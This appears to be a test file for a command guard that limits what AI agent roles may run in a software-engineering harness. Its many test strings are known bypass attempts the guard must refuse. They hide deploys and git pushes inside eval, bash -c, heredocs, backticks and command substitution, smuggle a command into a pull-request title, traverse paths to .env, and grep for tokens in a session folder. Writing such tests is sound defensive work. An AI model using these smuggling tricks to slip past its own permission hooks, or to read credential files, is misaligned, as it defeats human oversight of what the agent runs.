      'git log --oneline -3; echo "list.push($x)" > a.js',
    ]) {
      assert.equal(bash(role, c, ctx).allow, true, `${role}: ${c}`);
    }
  }
});

test('false-alarm fixes do not let a real push or deploy through', () => {
  const ctx = makeCtx();
  for (const role of ['builder', 'reviewer', 'lead-engineer', 'retro', 'qa-engineer']) {
    for (const c of [
      // Next to a harmless search.
      'grep -rnE "github|vercel" README.md && vercel deploy',
      'grep -q "a|b" f; git push origin main',
      'grep -rn "x" . | xargs vercel',
      'grep -h "x|vercel deploy" f | sh',
      'grep -h "x|vercel deploy" f | bash -s',
      'grep -h "x|vercel deploy" f 2>&1 | sh',
      'grep -h "x|vercel deploy" f |& sh',
      '(grep -h "x|vercel deploy" f) | sh',
      'rg --pre "x|vercel deploy" y',
      'git grep -O"x|vercel deploy" y',
      // Quotes that only look closed, or only look open.
      "grep x f # '\nvercel deploy\n#'",
      'grep \\" f ; vercel deploy ; echo \\"',
      "grep $'\\'' f ; vercel deploy ; echo '",
      'grep "a\nb" f\nvercel deploy',
      "cat <<E\ngrep '\nE\nvercel deploy\necho '",
      'grep “ \' ” ; vercel deploy ; echo “ \' ”',
      'grep "$(git push origin main)" f',
      'grep "`vercel deploy`" f',
      'grep "x" <(vercel deploy)',
      '"grep" x; vercel deploy',
      // A .push( call next to a real one.
      'git status; node -e "out.push(`${w}`)"; git push',
      'echo "out.push(1)" > a.js; git push origin main',
      'node -e "require(\'child_process\').execSync(\'git push\')"',
      'git .push origin main; git push',
    ]) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
    }
  }
});

test('deploy tools are refused behind anything that runs another command', () => {
  const ctx = makeCtx();
  for (const c of [
    'bash -c "vercel deploy"',
    "sh -c 'netlify deploy --prod'",
    'bash -lc "cd app && vercel deploy"',
    'bash -o pipefail -c "vercel deploy"',
    'eval "vercel --prod"',
    'npx -c "vercel"',
    'npm exec -- vercel deploy',
    'npm x vercel deploy',
    'bun x vercel',
    'ssh host "vercel deploy"',
    'ssh -p 22 host vercel deploy',
    'powershell -Command "vercel deploy"',
    'pwsh -NoProfile -c "vercel deploy"',
    'cmd /c vercel deploy',
    'iex "vercel deploy"',
    'Start-Process -FilePath vercel -ArgumentList deploy',
    'if true; then vercel; fi',
    'for x in a b; do vercel; done',
    '! vercel deploy',
    'nice -n 5 vercel',
    'timeout 5 vercel',
    'timeout -k 1 5m vercel deploy',
    'watch -n 1 vercel',
    'sudo -u x vercel',
    'env -u A B=1 vercel',
    'xargs -n 1 vercel < f',
    './node_modules/.bin/vercel deploy',
    'C:\\tools\\vercel.cmd deploy',
  ]) {
    assert.equal(bash('builder', c, ctx).allow, false, c);
    assert.equal(tool('builder', 'PowerShell', { command: c }, ctx).allow, false, `PS: ${c}`);
  }
  for (const c of [
    'timeout 60 npm test',
    'bash scripts/build.sh vercel',
    'sudo systemctl status render',
    'npm run render',
    'npx playwright test render',
    'if [ -f vercel.json ]; then cat vercel.json; fi',
    'node scripts/az.mjs',
    'env CI=1 npm test -- aws',
  ]) {
    assert.equal(bash('builder', c, ctx).allow, true, c);
  }
});

test('no agent may approve, join or remove packet copies', () => {
  const ctx = makeCtx();
  for (const role of ROLES) {
    for (const c of ['node "/p/scripts/copies.mjs" approve T3 abc1234', 'node C:\\p\\scripts\\copies.mjs join T1 T2', 'cd x && node scripts/copies.mjs remove all --discard', 'node /p/scripts/copies.mjs --port 4300 approve T3 abc1234', 'node /p/scripts/copies.mjs --discard remove all']) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
    }
  }
  assert.equal(bash('builder', 'git add scripts/copies.mjs', ctx).allow, true);
  assert.equal(bash('reviewer', 'cat scripts/copies.mjs', ctx).allow, true);
});

test('search text and .push( hide no command that would run', () => {
  const ctx = makeCtx();
  for (const c of [
    'git grep -nO"git push origin main; true" x',
    'git grep --open-files="git push origin main; true" x',
    'eval echo \\; grep "x|vercel deploy" f',
    'ssh web1 cd /srv/app \\; grep "x; git push origin main" f',
    'node -e "const g=require(\'simple-git\')(); g.push(\'origin\',\'main\').then(r=>console.log(`${r}`))"',
    'python3 -c "import git; git.Repo(\'.\').remote(\'origin\').push(\'$BRANCH\')"',
    'python3 -c "import git; git.Repo(\'.\').remote(\'origin\').push(\'main\')"',
  ]) assert.equal(bash('builder', c, ctx).allow, false, c);
});

test('backticks in text the shell does not run are only characters', () => {
  const ctx = makeCtx();
  for (const c of [
    "cat > a.md <<'EOF'\nUse the `render` prop.\nIt's `aws`-free.\nEOF",
    "echo '- `render()` returns JSX' >> CHANGELOG.md",
    "cat > a.md <<'EOF'\nUse `render` once.\nEOF\nnpm test",
  ]) assert.equal(bash('builder', c, ctx).allow, true, c);
  for (const c of [
    'echo `vercel deploy`',
    'echo "`vercel deploy`"',
    "bash -c 'echo `vercel deploy`'",
    "cat <<'EOF' | sh\n`vercel deploy`\nEOF",
    'cat <<EOF\n`vercel deploy`\nEOF',
    "cat <<'EOF'\nx\nEOF\necho `vercel deploy`",
    "echo \"it's\" `vercel deploy` \"it's\"",
    "echo x # don't\necho `vercel deploy` # don't",
    "echo \"<<'EOF'\"\necho `vercel deploy`\nEOF",
  ]) assert.equal(bash('builder', c, ctx).allow, false, c);
});

test('a gh address written with {owner}/{repo} hides no merge, release or push', () => {
  const ctx = makeCtx();
  for (const role of ROLES) {
    for (const c of [
      'gh api repos/{owner}/{repo}/pulls/3/merge -X PUT',
      'gh api repos/{owner}/{repo}/releases -f tag_name=v1',
      'gh api "repos/{owner}/{repo}/git/refs/heads/main" --method PATCH -f sha=abc',
      'gh api repos/{owner}/{repo}/merges --input body.json',
      'gh pr {merge,3}',
      'git {push,origin,main}',
    ]) assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
  }
  assert.equal(bash('reviewer', 'gh api repos/{owner}/{repo}/pulls/3', ctx).allow, true);
  assert.equal(bash('release-engineer', 'gh api "repos/{owner}/{repo}/pulls?state=open&head=o:feat/x" --jq ".[].html_url"', ctx).allow, true);
});

test('the release engineer may open a pull request through gh api, in one exact form', () => {
  const ctx = makeCtx();
  // The reading commands of its rulebook.
  for (const c of [
    'gh api repos/{owner}/{repo} --jq .full_name',
    `gh api "repos/{owner}/{repo}/pulls?state=open&per_page=100" --jq '.[] | select(.head.ref == "feat/merge-x") | .html_url'`,
    "gh api repos/{owner}/{repo}/pulls/12 --jq '[.state, .draft, .base.ref, .head.ref]'",
  ]) assert.equal(bash('release-engineer', c, ctx).allow, true, c);
  const ok = 'gh api repos/{owner}/{repo}/pulls -f title="Kgrtes sprint: 2026-11-06-merge-duplicates" -f head=feat/x -f base=main -F body=@.claude/engineering/sprints/2026-11-06-merge-duplicates.pr-body.md';
  assert.equal(bash('release-engineer', ok, ctx).allow, true);
  assert.equal(bash('release-engineer', `${ok} --jq .html_url`, ctx).allow, true);
  for (const role of ['builder', 'reviewer', 'lead-engineer', 'retro', 'qa-engineer']) assert.equal(bash(role, ok, ctx).allow, false, role);
  for (const c of [
    ok.replace('/pulls', '/pulls/3/merge'),
    ok.replace('/pulls', '/releases'),
    ok.replace('{owner}/{repo}', 'other/project'),
    ok.replace('.claude/engineering/sprints/', '../'),
    ok.replace('.claude/engineering/sprints/2026-11-06-merge-duplicates.pr-body.md', '.env'),
    ok.replace('.claude/engineering/sprints/', '.claude/engineering/sprints/../../../'),
    ok.replace('title="', 'title="$(git push origin main)'),
    `${ok} -X PUT`,
    `${ok} && gh pr merge 3`,
    `${ok}\ngh api repos/{owner}/{repo}/pulls/3/merge -X PUT`,
    `cd x && ${ok}`,
  ]) assert.equal(bash('release-engineer', c, ctx).allow, false, c);
});

test('a program named like a JavaScript built-in does not crash the guard', () => {
  const ctx = makeCtx();
  for (const c of ['npx constructor', 'constructor foo', 'echo hi; constructor()', 'node -e "class A { constructor(x) { this.x = x } }"', 'toString x', 'hasOwnProperty y', '__proto__ z']) {
    assert.equal(bash('builder', c, ctx).allow, true, c);
  }
});

test('false alarms: words in source code and local programs are not deploy tools', () => {
  const ctx = makeCtx();
  for (const role of ['lead-engineer', 'builder', 'reviewer', 'release-engineer']) {
    for (const c of [
      'render out.png',
      './render scene.json',
      'time render scene.json',
      'render_scene=1 node shot.mjs',
      'node -e "const a = 1; render(a)"',
      "node -e 'let fly = 2; surge = 1; console.log(fly)'",
      "node --input-type=module -e 'import { render } from \"./a.mjs\"; render(1)'",
      'python3 -c "az = 3; print(az)"',
      "python3 - <<'EOF'\nimport numpy as np\ndef render(x):\n    return (np * 2)\nrender (1)\nfly = 3\nEOF",
      "cat > tools/render.py <<'EOF'\nsurge = [1]\nrender (surge)\nEOF\npython3 tools/render.py",
      "node - <<'EOF'\nconst { chromium } = require('playwright');\nconst box = { helm: 1 };\nrender (box);\nEOF",
      "python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['ffmpeg', '-i', 'a.wav'])\nrender (x)\nsurge = 4\nEOF",
    ]) assert.equal(bash(role, c, ctx).allow, true, `${role}: ${c}`);
  }
});

test('the source-code exception lets no real deploy through', () => {
  const ctx = makeCtx();
  for (const c of [
    'render deploys create srv-1',
    './render deploys create srv-1',
    'npx render out.png',
    'bunx render x',
    'bash -c "render deploys create"',
    'render $(echo deploys) create',
    'fly deploy',
    'az webapp up',
    'surge ./dist',
    'surge',
    'np',
    'np minor',
    'helm upgrade x y',
    "node -e \"require('child_process').execSync('fly deploy')\"",
    "node -e 'require(\"child_process\").execSync(\"az webapp up\")'",
    "node -e 'render(1)' && fly deploy",
    "node -e 'render(1)'; surge ./dist",
    "node -e \"require('child_process').execSync('vercel deploy')\"",
    'python3 -c "import os; os.system(\'helm upgrade x y\')"',
    "python3 - <<'EOF'\nimport subprocess\nsubprocess.run('fly deploy', shell=True)\nEOF",
    "python3 - <<'EOF'\nx = 1\nEOF\nfly deploy",
    "bash <<'EOF'\nfly deploy\nEOF",
    "cat <<'EOF' | sh\nsurge ./dist\nEOF",
    "cat <<'EOF' | fish\nsurge ./dist\nEOF",
    "cat > d.sh <<'EOF'\nfly deploy\nEOF\nbash d.sh",
    'cat <<EOF\n$(fly deploy)\nEOF',
    'node -e "1 $(surge ./dist)"',
    "ssh host node -e 'x'; fly deploy",
    "echo \\' ; fly deploy ; echo \\'",
  ]) assert.equal(bash('builder', c, ctx).allow, false, c);
});

test('the secret check may look for the private folder in a list of file names', () => {
  const ctx = makeCtx();
  for (const c of [
    "git diff --name-only --diff-filter=ACMR origin/main...HEAD | grep -cE '(^|/)\\.kgrtes/'; echo \"exit $?\"",
    "git diff --name-only origin/main...HEAD | grep -E '(^|/)\\.kgrtes/' || echo none",
  ]) assert.equal(bash('release-engineer', c, ctx).allow, true, c);
  for (const c of [
    'grep -r token ~/.kgrtes/sessions; echo "exit $?"',
    'cat ~/.kgrtes/sessions/a.json; echo $?',
    "grep -l x $(ls | grep '.kgrtes/'); echo $?",
  ]) assert.equal(bash('release-engineer', c, ctx).allow, false, c);
});
